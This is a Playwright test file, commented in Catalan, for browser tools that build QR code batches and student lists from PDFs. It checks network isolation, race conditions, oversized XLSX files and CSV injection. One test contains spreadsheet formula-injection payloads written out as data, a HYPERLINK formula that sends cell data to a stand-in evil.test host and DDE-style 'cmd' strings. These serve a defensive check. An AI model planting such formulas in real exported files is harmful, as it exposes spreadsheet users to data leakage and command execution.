// Seguretat i privacitat de les eines que treballen dins del navegador. Totes les dades són inventades.
const { test, expect } = require('@playwright/test');
const fs = require('fs');

const ORIGIN = 'http://127.0.0.1:18640';

// Talla qualsevol petició a un altre domini i la registra.
async function isolate(page) {
  const external = [];
  await page.route(url => !url.href.startsWith(ORIGIN) && !/^(blob|data):$/.test(url.protocol), route => {
    external.push(route.request().url());
    return route.abort();
  });
  return external;
}

async function openBatch(page, name, content) {
  await page.goto('/eines/qr-local/index.html');
  await page.locator('[data-tab="batch"]').click();
  await page.setInputFiles('#batchFile', { name, mimeType: 'application/octet-stream', buffer: Buffer.from(content) });
}

async function manifest(page) {
  const [download] = await Promise.all([page.waitForEvent('download'), page.locator('#generateBatch').click()]);
  const zip = fs.readFileSync(await download.path()).toString('base64');
  return page.evaluate(async data => {
    const file = (await window.JSZip.loadAsync(data, { base64: true })).file(/manifest\.csv$/)[0];
    return file.async('text');
  }, zip);
}

// Llig un CSV com un full de càlcul que usa `separator` (Excel en castellà o valencià usa el punt i coma).
function cells(csv, separator) {
  const out = [];
  let cell = '', quoted = false, start = true;
  for (let i = 0; i < csv.length; i++) {
    const char = csv[i];
    if (quoted) {
      if (char === '"' && csv[i + 1] === '"') { cell += '"'; i++; } else if (char === '"') quoted = false; else cell += char;
    } else if (char === '"' && start) { quoted = true; start = false; }
    else if (char === separator || char === '\n' || char === '\r') { out.push(cell); cell = ''; start = true; }
    else { cell += char; start = false; }
  }
  return out.concat(cell);
}

test.describe('QR Local', () => {
  test('el manifest del lot no conté fórmules de full de càlcul', async ({ page }) => {
    await isolate(page);
    const rows = ['=HYPERLINK("http://evil.test/?"&A1,"obri")', "+cmd|' /C calc'!A0", '-1+1', '@SUM(1)',
      "text;=cmd|' /C calc'!A0", 'text\n=1+1', 'text;"=1+1"', '+34 600 000 000', 'https://exemple.test/?a=1'];
    await openBatch(page, 'lot.csv', 'Contingut\n' + rows.map(row => `"${row.replace(/"/g, '""')}"`).join('\n'));
    await expect(page.locator('#batchInfo')).toContainText('9 filas');
    const csv = await manifest(page);
    for (const separator of [',', ';', '\t']) {
      const formulas = cells(csv.replace(/^\uFEFF/, ''), separator).filter(cell => /^\s*[=+\-@]/.test(cell) && !/^[+-]?[\d .,]+$/.test(cell));
      expect(formulas, `separador ${JSON.stringify(separator)}`).toEqual([]);
    }
    // Els telèfons i les adreces es conserven tal com són.
    expect(csv).toContain(',+34 600 000 000\r\n');
    expect(csv).toContain(',https://exemple.test/?a=1');
  });

  test('les columnes amb el mateix nom no es mesclen', async ({ page }) => {
    await isolate(page);
    await openBatch(page, 'lot.csv', 'Nom,Nom,__proto__,Nom (2)\nAlumna A,Alumna B,Alumna C,Alumna D\n');
    const options = page.locator('#contentCol option');
    await expect(options).toHaveText(['Nom', 'Nom (2)', '__proto__', 'Nom (2) (2)']);
    for (const [index, value] of ['Alumna A', 'Alumna B', 'Alumna C', 'Alumna D'].entries()) {
      await page.locator('#contentCol').selectOption({ index });
      await expect(page.locator('#batchPreview')).toContainText(`←  ${value}`);
    }
  });

  for (const [name, ref, rows] of [
    ['una cel·la fora dels límits d’Excel', 'ZZZZZZ1', 1],
    ['moltes files fins a l’última columna', 'XFD', 3000],
    ['40.000 files amb dades en A i XFD', 'XFD', 40000],
  ]) {
    test(`un XLSX amb ${name} no bloqueja la pàgina`, async ({ page }) => {
      await isolate(page);
      await page.goto('/eines/qr-local/index.html');
      const xlsx = await page.evaluate(async ([cell, count]) => {
        const zip = new window.JSZip();
        const row = i => `<row><c r="A${i}"><v>1</v></c><c r="${count > 1 ? cell + i : cell}"><v>1</v></c></row>`;
        zip.file('xl/worksheets/sheet1.xml', `<worksheet><sheetData>${Array.from({ length: count }, (_, i) => row(i + 1)).join('')}</sheetData></worksheet>`);
        return zip.generateAsync({ type: 'base64', compression: 'DEFLATE' });
      }, [ref, rows]);
      expect(xlsx.length).toBeLessThan(rows === 40000 ? 300000 : 30000);
      await page.locator('[data-tab="batch"]').click();
      const start = Date.now();
      await page.setInputFiles('#batchFile', { name: 'lot.xlsx', mimeType: 'application/zip', buffer: Buffer.from(xlsx, 'base64') });
      const error = ref === 'XFD' ? /^Error: La tabla es demasiado grande/ : /^Error: El Excel contiene una celda fuera/;
      await expect(page.locator('#batchInfo')).toHaveText(error, { timeout: 5000 });
      expect(Date.now() - start).toBeLessThan(5000);
    });
  }
});

test('QR Local numera moltes capçaleres iguals sense bloquejar la pestanya', async ({ page }) => {
  await isolate(page);
  await page.goto('/eines/qr-local/index.html');
  const result = await page.evaluate(() => {
    const start = performance.now();
    const table = tableFromRows([Array(10000).fill('Nom'), ['A']]);
    return { last: table.headers.at(-1), ms: performance.now() - start };
  });
  expect(result.last).toBe('Nom (10000)');
  expect(result.ms).toBeLessThan(5000);
});

test('QR Local descarta el lot anterior si el fitxer nou no es pot llegir', async ({ page }) => {
  await isolate(page);
  await openBatch(page, 'primer.csv', 'Nom\nProva A');
  await expect(page.locator('#batchPreview')).toContainText('Prova A');
  await page.setInputFiles('#batchFile', { name: 'buit.csv', mimeType: 'text/csv', buffer: Buffer.alloc(0) });
  await expect(page.locator('#batchInfo')).toContainText('Error:');
  await expect(page.locator('#batchPreview')).not.toContainText('Prova A');
  await expect(page.locator('#contentCol option')).toHaveCount(0);
  await page.locator('#generateBatch').click();
  await expect(page.locator('#batchStatus')).toContainText('Primero abre un CSV o XLSX.');
});

test('QR Local conserva tots els QR si un nom coincidix amb un sufix automàtic', async ({ page }) => {
  await isolate(page);
  await openBatch(page, 'lot.csv', 'Codi,Nom\nA,Fitxa\nB,Fitxa_fila_4\nC,Fitxa');
  await page.locator('#nameCol').selectOption({ label: 'Nom' });
  await page.locator('#useSeq').uncheck();
  const csv = await manifest(page);
  const names = csv.trim().split('\r\n').slice(1).map(row => row.split(',')[1]);
  expect(names).toHaveLength(3);
  expect(new Set(names).size).toBe(3);
});

async function startPendingPdf(page, lang) {
  await isolate(page);
  await page.goto(`/eines/pdf-a-llista-alumnat/index.html?lang=${lang}`);
  await expect(page.locator('html')).toHaveAttribute('data-lang-code', lang);
  // Retardem el resultat per a poder canviar la selecció durant la lectura.
  await page.evaluate(() => {
    window.pdfjsLib = { GlobalWorkerOptions: {}, getDocument: () => ({
      promise: new Promise(resolve => {
        window.finishReading = () => resolve({
          numPages: 1, getPage: async () => ({ getTextContent: async () => ({ items: [{ str: 'Prova Fictícia' }] }) }),
        });
      }),
    }) };
  });
  await page.setInputFiles('#pdfFile', { name: 'llista.pdf', mimeType: 'application/pdf', buffer: Buffer.from('PDF') });
  await page.waitForFunction(() => !!window.finishReading);
  await expect(page.locator('#loadBtn')).toBeDisabled();
}

for (const lang of ['va', 'es']) {
  test(`PDF (${lang}): esborrar durant la lectura impedix que tornen els noms`, async ({ page }) => {
    await startPendingPdf(page, lang);
    await page.locator('#clearBtn').click();
    await page.evaluate(() => window.finishReading());
    await expect(page.locator('#loadBtn')).toBeEnabled();
    await expect(page.locator('#names')).toHaveValue('');
    await expect(page.locator('#status')).toContainText(lang === 'va' ? 'Llista esborrada' : 'Lista borrada');
  });

  for (const [label, selection, status] of [
    ['un fitxer que no és PDF', { name: 'prova.txt', mimeType: 'text/plain', buffer: Buffer.from('text') },
      lang === 'va' ? "No s'ha pogut llegir" : 'No se pudo leer'],
    ['una selecció buida', [], 'Selecciona un PDF'],
  ]) {
    test(`PDF (${lang}): ${label} durant la lectura reactiva el botó`, async ({ page }) => {
      await startPendingPdf(page, lang);
      await page.setInputFiles('#pdfFile', selection);
      await page.evaluate(() => window.finishReading());
      await expect(page.locator('#loadBtn')).toBeEnabled();
      await expect(page.locator('#names')).toHaveValue('');
      await expect(page.locator('#status')).toContainText(status);
    });
  }

  test(`PDF (${lang}): un PDF trencat no permet exportar la classe anterior`, async ({ page }) => {
    await isolate(page);
    await page.setContent('<p>Prova Alfa</p><p>Prova Beta</p>');
    const buffer = await page.pdf();
    await page.goto(`/eines/pdf-a-llista-alumnat/index.html?lang=${lang}`);
    await expect(page.locator('html')).toHaveAttribute('data-lang-code', lang);
    const file = page.locator('#pdfFile');
    await file.setInputFiles({ name: '1A.pdf', mimeType: 'application/pdf', buffer });
    await expect(page.locator('#names')).toHaveValue('Prova Alfa\nProva Beta');

    await file.setInputFiles({ name: '1B.pdf', mimeType: 'application/pdf', buffer: Buffer.from('PDF') });
    const status = page.locator('#status');
    await expect(status).toContainText(lang === 'va' ? "No s'ha pogut llegir" : 'No se pudo leer');
    const downloads = [];
    page.on('download', download => downloads.push(download.suggestedFilename()));
    await page.locator('#csvBtn').click();
    expect.soft(await status.textContent()).toContain(lang === 'va' ? "No s'han detectat noms" : 'No se han detectado nombres');
    expect.soft(await page.locator('#names').inputValue()).toBe('');
    expect(downloads).toEqual([]);
  });
}

test('QR Local manté el nom del ZIP si es carrega un altre lot mentrestant', async ({ page }) => {
  await isolate(page);
  await openBatch(page, 'primer.csv', 'Nom\nProva A');
  await expect(page.locator('#batchPreview')).toContainText('Prova A');
  await page.evaluate(() => {
    const generate = JSZip.prototype.generateAsync;
    JSZip.prototype.generateAsync = async function (...args) {
      await new Promise(resolve => { window.resumeZip = resolve; });
      return generate.apply(this, args);
    };
  });
  await page.locator('#generateBatch').click();
  await page.waitForFunction(() => !!window.resumeZip);
  await page.setInputFiles('#batchFile', { name: 'segon.csv', mimeType: 'text/csv', buffer: Buffer.from('Nom\nProva B') });
  await expect(page.locator('#batchPreview')).toContainText('Prova B');
  const download = page.waitForEvent('download');
  await page.evaluate(() => window.resumeZip());
  expect((await download).suggestedFilename()).toBe('primer_QR.zip');
});
